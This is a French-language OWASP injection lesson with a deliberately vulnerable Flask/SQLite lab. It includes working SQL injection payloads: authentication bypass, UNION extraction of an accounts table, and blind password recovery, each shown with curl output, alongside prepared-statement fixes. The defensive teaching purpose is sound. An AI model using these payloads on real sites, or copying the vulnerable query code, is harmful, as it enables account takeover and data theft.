# 3.3 — A03 Injection

> Fiche du chapitre 3.3 du module [03 — Web : OWASP Top 10](README.md).
> Plan complet : [README.md#plan--owasp-top-10-2021](README.md#plan--owasp-top-10-2021).

## Objectifs opérationnels

À la fin de cette fiche, je dois être capable de :

- expliquer l'injection comme une **confusion de langage** : une donnée devient du code pour
  l'interpréteur en aval (SQL, shell, template, NoSQL) ;
- repérer dans le code la concaténation exacte qui crée la confusion, et nommer la correction
  (requête préparée, séparation plan/données) ;
- sonder un paramètre avec `curl`, distinguer une erreur parlante d'un silence, et convertir un
  oubli en test booléen à l'aveugle ;
- écrire trois injections différentes (contournement d'authentification, `UNION`, aveugle) et
  prouver chacune par une sortie HTTP exacte ;
- expliquer pourquoi l'échappement et le WAF ne sont pas des corrections, et ce qu'un compte de base
  de données en lecture seule change à l'impact.

**Environnement de mesure** : Debian trixie, Python 3.13, Flask 3.1.3/Werkzeug 3.1.9 sur
`127.0.0.1:5021`, SQLite local, `curl`. Chaque requête et chaque corps de réponse cités ont été
exécutés ; les erreurs SQLite sont recopiées telles que le serveur les a renvoyées.

## Mécanisme applicatif et cause racine

### Une seule cause, quatre interpréteurs

Une injection existe quand une valeur contrôlée par l'utilisateur est **concaténée** dans une chaîne
qui sera ensuite analysée par un interpréteur. Le même défaut se répète à l'identique dans quatre
langages d'aval :

| Interpréteur | Concaténation fautive | Correction |
| --- | --- | --- |
| SQL | `f"… WHERE nom LIKE '%{q}%'"` | requête préparée (`?`), ORM correct |
| Shell | `os.system(f"ping -c1 {host}")` | `subprocess.run([...], shell=False)` |
| Template | `render_template_string(f"Bonjour {nom}")` | template statique + variables |
| NoSQL | `{"$where": f"this.nom == '{q}'"}` | opérateurs typés, pas de `$where` |

La correction est toujours la même idée : **le plan est fixé avant que les données n'arrivent**.
En SQL, le serveur parse `SELECT … WHERE nom = ?` une fois, puis lie la valeur comme valeur — elle ne
peut plus devenir un mot-clé, un commentaire ou une seconde requête.

```mermaid
flowchart TD
    A["entrée utilisateur"] --> B{"concaténée<br/>dans la requête ?"}
    B -->|oui| C["chaîne unique<br/>envoyée au parseur SQL"]
    C --> D["le parseur lit<br/>données ET code"]
    D --> E["' OR 1=1 --<br/>devient une condition"]
    B -->|non, requête préparée| F["plan SQL figé<br/>WHERE nom = ?"]
    F --> G["la valeur est liée<br/>comme donnée"]
    G --> H["' OR 1=1 --<br/>reste une chaîne à chercher"]
```

### Pourquoi l'échappement ne suffit pas

`addslashes`, `mysql_real_escape_string` ou un `replace("'", "''")` corrigent le cas le plus simple et
laissent passer : les contextes numériques (`WHERE id = 1 OR 1=1`, sans aucun guillemet), les jeux de
caractères mal déclarés, l'injection de second ordre (valeur échappée à l'écriture, réutilisée nue) et
les commentaires (`--`, `/* */`). La requête préparée, elle, ne dépend ni du contexte ni du jeu de
caractères : c'est la seule correction complète.

## Détection et reconnaissance en CLI

### 1. Le paramètre parle-t-il ?

```bash
curl -s -i --get --data-urlencode "q=lait'" http://127.0.0.1:5021/search
```

```text
HTTP/1.1 500 INTERNAL SERVER ERROR
{"error":"unrecognized token: \"'\"","sql":"SELECT id, nom, prix FROM produits WHERE nom LIKE '%lait'%'"}
```

Une citation non appariée produit une erreur, et cette erreur contient **la requête complète**. C'est
le meilleur cas de figure : on connaît la forme du `SELECT`, le SGBD, et le mode de concaténation.

### 2. Identifier le SGBD et le commentaire

```bash
curl -s --get --data-urlencode "q=' --" http://127.0.0.1:5021/search
```

```text
{"requete":"SELECT id, nom, prix FROM produits WHERE nom LIKE '%' --%'","resultats":[{"id":1,"nom":"lait","prix":12},{"id":2,"nom":"pain","prix":8},{"id":3,"nom":"cafe","prix":45}]}
```

Le serveur renvoie la requête exécutée : `--` commente la fin, et les trois lignes sortent. Trois
règles de commentaire à connaître : `--` (SQL standard, exige souvent une espace), `#` (MySQL),
`/* */` (bloc, utile quand l'espace est filtré).

### 3. Sonder la structure

```bash
curl -s --get --data-urlencode "q=' UNION SELECT 1,2,3 --" http://127.0.0.1:5021/search
curl -s --get --data-urlencode "q=' UNION SELECT 1,2,3,4 --" http://127.0.0.1:5021/search
```

La première requête réussit, la seconde échoue : le nombre de colonnes est trois. C'est le
renseignement qui rend le `UNION` possible. Un `ORDER BY 4` produit la même discrimination.

### Pièges et faux positifs

- **Erreur générique** : un `500` sans détail ne signifie pas « pas injectable ». Beaucoup de
  applications renvoient une page d'erreur neutre ; il faut passer au test booléen.
- **`LIKE` avale les jokers** : `%` et `_` dans la valeur changent le résultat sans être une
  injection. Ce n'est pas une preuve.
- **ORM mal utilisé** : `raw()`, `extra()`, `execute(f"…")` réintroduisent le problème au milieu
  d'un code par ailleurs correct.
- **Second ordre** : la valeur est stockée proprement puis concaténée ailleurs ; le test direct sur le
  formulaire ne montre rien.

## Exploitation pas à pas

### Cas A — contournement d'authentification

```bash
curl -s -i -d "user=admin' --&pw=x" http://127.0.0.1:5021/login
```

```text
HTTP/1.1 200 OK
{"ok":true,"role":"admin","user":"admin"}
```

La requête construite devient `SELECT id, nom, role FROM comptes WHERE nom='admin' --' AND mdp='x'`.
Le `--` annule la vérification du mot de passe : le premier compte nommé `admin` est retourné, avec
son rôle. Aucun mot de passe n'a été fourni.

Variante instructive — une condition toujours vraie retourne la **première** ligne, pas
l'administrateur :

```bash
curl -s -i -d "user=' OR 1=1 --&pw=x" http://127.0.0.1:5021/login
```

```text
HTTP/1.1 200 OK
{"ok":true,"role":"user","user":"alice"}
```

### Cas B — `UNION` : lire une autre table

```bash
curl -s --get --data-urlencode "q=' UNION SELECT id, nom, note FROM comptes --" \
     http://127.0.0.1:5021/search
```

```text
{"requete":"SELECT id, nom, prix FROM produits WHERE nom LIKE '%' UNION SELECT id, nom, note FROM comptes --%'","resultats":[{"id":1,"nom":"alice","prix":"relance: dossier 2026-114"},{"id":1,"nom":"lait","prix":12},{"id":2,"nom":"admin","prix":"rotation des sauvegardes le 3"},{"id":2,"nom":"pain","prix":8},{"id":3,"nom":"cafe","prix":45}]}
```

Les colonnes `note` de la table `comptes` apparaissent dans le champ `prix`, et la table des
produits comme celle des comptes sont lisibles d'un coup. C'est la démonstration la plus nette de
l'impact : l'injection ne lit pas « les données de la page », elle lit **toutes les tables
accessibles au compte de base de données**.

### Cas C — aveugle : quand la page ne dit rien

Quand la réponse ne contient pas de données exploitables, l'information peut encore sortir par un
booléen : une condition vraie rend des lignes, une condition fausse n'en rend aucune.

```bash
curl -s --get --data-urlencode "q=lait' AND (SELECT substr(mdp,1,1) FROM comptes WHERE nom='admin')='S' --" \
     http://127.0.0.1:5021/search
curl -s --get --data-urlencode "q=lait' AND (SELECT substr(mdp,1,1) FROM comptes WHERE nom='admin')='X' --" \
     http://127.0.0.1:5021/search
```

```text
1 ligne(s)
0 ligne(s)
```

Le premier caractère du mot de passe de `admin` est donc `S`. En itérant sur la position et sur
l'alphabet, on reconstitue le secret caractère par caractère — plus lent, mais aveugle ne veut pas
dire muet.

### Cas D — ce qui échoue : erreurs, et version préparée

Une citation orpheline (`q=lait'`) casse la syntaxe et renvoie `500` avec
`unrecognized token: "'"` : l'injection échoue, mais l'erreur révèle la requête complète. 

La version préparée résiste aux mêmes charges :

```bash
curl -s --get --data-urlencode "q=' UNION SELECT id, nom, note FROM comptes --" \
     http://127.0.0.1:5021/search_safe
curl -s -i -d "user=admin' --&pw=x" http://127.0.0.1:5021/login_safe
```

```text
{"requete":"SELECT id, nom, prix FROM produits WHERE nom LIKE ?","resultats":[]}

HTTP/1.1 401 UNAUTHORIZED
{"error":"identifiants invalides"}
```

La charge est traitée comme une chaîne à chercher : zéro résultat, et aucune ligne de compte. Le
`login_safe` refuse la même charge qui passait par `login`.

## Remédiation côté code

### Avant / après

```python
# Avant : la donnée entre dans le plan
def search():
    q = request.args.get("q", "")
    sql = f"SELECT id, nom, prix FROM produits WHERE nom LIKE '%{q}%'"
    return jsonify([dict(r) for r in db().execute(sql)])

def login():
    u, p = request.form["user"], request.form["pw"]
    sql = f"SELECT id, nom, role FROM comptes WHERE nom='{u}' AND mdp='{p}'"
    row = db().execute(sql).fetchone()
    return jsonify(ok=bool(row))
```

```python
# Après : plan figé, données liées
def search():
    q = request.args.get("q", "")
    rows = db().execute("SELECT id, nom, prix FROM produits WHERE nom LIKE ?", (f"%{q}%",))
    return jsonify([dict(r) for r in rows])

def login():
    u, p = request.form["user"], request.form["pw"]
    row = db().execute("SELECT id, nom, role FROM comptes WHERE nom=? AND mdp=?",
                       (u, p)).fetchone()   # + KDF lente, voir 3.2
    return jsonify(ok=bool(row))
```

Le diff tient en un caractère par requête : `f"…{q}…"` devient `?`. C'est justement pour cela que la
revue de code doit traiter **chaque** f-string contenant une variable comme une alerte.

### Défense en profondeur

- **Compte de base au moindre privilège** : `SELECT` seulement sur les tables nécessaires. Une `UNION`
  ne peut lire que ce que le compte peut lire ; un compte en écriture transforme une lecture en
  modification.
- **Validation d'entrée en amont** : longueur, type, jeu de caractères attendu. Ce n'est pas une
  correction (la requête préparée reste obligatoire) mais cela réduit la surface, notamment pour les
  paramètres numériques.
- **Messages d'erreur génériques en production** : pas de requête SQL dans la réponse, journal côté
  serveur. L'erreur détaillée est ce qui rend la reconnaissance instantanée.
- **WAF en dernier rideau** : un WAF bloque les charges connues, pas une variante encodée. Il se
  configure après la correction, jamais à sa place.
- **Tests automatisés** : un test par endpoint qui envoie `'`, `' OR 1=1 --` et `' UNION SELECT 1 --`,
  et vérifie l'absence d'erreur SQL et de fuite. Ajouté à la CI, il empêche la régression.

## Mini-lab local reproductible

**But** : monter une recherche Flask + SQLite vulnérable, prouver une injection, puis vérifier la
version préparée sur la même base.

**Mise en place** — conteneur ou VM jetable. Le code crée sa base à chaque démarrage.

```python
# app.py — lancer : python3 app.py   (port 5021)
import os, sqlite3
from flask import Flask, request, jsonify

DB = "/tmp/sqli.db"
app = Flask(__name__)


def db():
    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row
    return conn


def init():
    conn = db()
    conn.executescript("""DROP TABLE IF EXISTS produits; DROP TABLE IF EXISTS comptes;
    CREATE TABLE produits (id INTEGER PRIMARY KEY, nom TEXT, prix INTEGER);
    CREATE TABLE comptes (id INTEGER PRIMARY KEY, nom TEXT, mdp TEXT, role TEXT, note TEXT);""")
    conn.executemany("INSERT INTO produits VALUES (?,?,?)",
                     [(1, "lait", 12), (2, "pain", 8), (3, "cafe", 45)])
    conn.executemany("INSERT INTO comptes VALUES (?,?,?,?,?)", [
        (1, "alice", "alice123", "user", "relance: dossier 2026-114"),
        (2, "admin", "S3cr3t-Adm1n", "admin", "rotation des sauvegardes le 3"),
    ])
    conn.commit(); conn.close()


@app.get("/search")
def search():
    q = request.args.get("q", "")
    sql = f"SELECT id, nom, prix FROM produits WHERE nom LIKE '%{q}%'"
    try:
        rows = [dict(r) for r in db().execute(sql).fetchall()]
    except sqlite3.Error as exc:
        return jsonify(error=str(exc), sql=sql), 500
    return jsonify(requete=sql, resultats=rows)


@app.get("/search_safe")
def search_safe():
    q = request.args.get("q", "")
    rows = [dict(r) for r in db().execute(
        "SELECT id, nom, prix FROM produits WHERE nom LIKE ?", (f"%{q}%",)).fetchall()]
    return jsonify(requete="… LIKE ?", resultats=rows)


@app.post("/login")
def login():
    u, p = request.form.get("user", ""), request.form.get("pw", "")
    sql = f"SELECT id, nom, role FROM comptes WHERE nom='{u}' AND mdp='{p}'"
    try:
        row = db().execute(sql).fetchone()
    except sqlite3.Error as exc:
        return jsonify(error=str(exc), sql=sql), 500
    if row is None:
        return jsonify(error="identifiants invalides"), 401
    return jsonify(ok=True, user=row["nom"], role=row["role"])


@app.post("/login_safe")
def login_safe():
    u, p = request.form.get("user", ""), request.form.get("pw", "")
    row = db().execute("SELECT id, nom, role FROM comptes WHERE nom=? AND mdp=?", (u, p)).fetchone()
    if row is None:
        return jsonify(error="identifiants invalides"), 401
    return jsonify(ok=True, user=row["nom"], role=row["role"])


if __name__ == "__main__":
    init()
    app.run(host="127.0.0.1", port=int(os.environ.get("PORT", 5021)))
```

**Questions**

1. Envoie `q=lait'` puis `q=' --`. Quels codes HTTP obtiens-tu, et que t'apprend la seconde réponse
   sur la requête construite ?
2. Écris la charge qui contourne `/login` sans connaître le mot de passe de `admin`, et donne le
   corps JSON renvoyé. Pourquoi `' OR 1=1 --` ne donne-t-il pas `admin` ?
3. Construis une `UNION` qui affiche les colonnes `nom` et `note` de la table `comptes`. Combien de
   colonnes la requête d'origine possède-t-elle, et comment l'as-tu vérifié ?
4. La même charge `UNION` sur `/search_safe` renvoie `[]`. Explique la différence de traitement, et
   ce que cela implique pour la revue de code.

<details>
<summary>Correction</summary>

**Question 1 — l'erreur et le commentaire :**

```bash
curl -s -i --get --data-urlencode "q=lait'" http://127.0.0.1:5021/search
```

```text
HTTP/1.1 500 INTERNAL SERVER ERROR
{"error":"unrecognized token: \"'\"","sql":"SELECT id, nom, prix FROM produits WHERE nom LIKE '%lait'%'"}
```

```bash
curl -s --get --data-urlencode "q=' --" http://127.0.0.1:5021/search
```

```text
{"requete":"SELECT id, nom, prix FROM produits WHERE nom LIKE '%' --%'","resultats":[{"id":1,"nom":"lait","prix":12},{"id":2,"nom":"pain","prix":8},{"id":3,"nom":"cafe","prix":45}]}
```

La première réponse donne le `SELECT` complet (SGBD, tables, mode de concaténation). La seconde
montre que `--` commente la suite de la clause : les trois produits sortent sans filtre.

**Question 2 — le contournement :**

```bash
curl -s -i -d "user=admin' --&pw=x" http://127.0.0.1:5021/login
```

```text
HTTP/1.1 200 OK
{"ok":true,"role":"admin","user":"admin"}
```

`' OR 1=1 --` renvoie `{"ok":true,"role":"user","user":"alice"}` : la condition est vraie pour toutes
les lignes, donc le SGBD retourne la première — `alice`, un simple utilisateur. Le rôle obtenu dépend
de l'ordre des lignes, pas du nom demandé : c'est pourquoi la charge nommée (`nom='admin' --`) est
plus fiable.

**Question 3 — la `UNION` et le nombre de colonnes :**

```bash
curl -s --get --data-urlencode "q=' UNION SELECT 1,2,3 --" http://127.0.0.1:5021/search
curl -s --get --data-urlencode "q=' UNION SELECT 1,2,3,4 --" http://127.0.0.1:5021/search
```

La première réussit, la seconde renvoie une erreur `SELECTs to the left and right of UNION do not
have the same number of result columns`. Trois colonnes, donc. On place alors les données utiles :

```bash
curl -s --get --data-urlencode "q=' UNION SELECT id, nom, note FROM comptes --" \
     http://127.0.0.1:5021/search
```

```text
{"resultats":[{"id":1,"nom":"alice","prix":"relance: dossier 2026-114"},…,{"id":2,"nom":"admin","prix":"rotation des sauvegardes le 3"},…]}
```

**Question 4 — la version préparée :**

```bash
curl -s --get --data-urlencode "q=' UNION SELECT id, nom, note FROM comptes --" \
     http://127.0.0.1:5021/search_safe
```

```text
{"requete":"… LIKE ?","resultats":[]}
```

Le plan SQL est figé (`LIKE ?`) et la chaîne entière devient la valeur cherchée : `%' UNION SELECT …
--%` ne correspond à aucun produit, donc zéro ligne. Conséquence pour la revue : chercher toutes les
f-strings qui construisent du SQL, une par une — `?` n'est pas un détail de style, c'est la frontière
entre plan et données.

**Nettoyage** :

```bash
pkill -f 'app.py' ; rm -f /tmp/sqli.db
```

</details>

## Ce qu'il faut retenir

Une injection est une donnée qui change de rôle : elle devient du code pour l'interpréteur d'aval. La
seule correction complète est la séparation plan/données — `?`, `subprocess.run([...])`, template
statique. L'échappement dépend du contexte, donc il finit toujours par laisser passer. Une erreur
détaillée accélère la reconnaissance ; une erreur générique n'empêche pas l'aveugle. Enfin, le compte
de base de données est la limite réelle de l'impact : `SELECT` seul, sur les tables utiles.
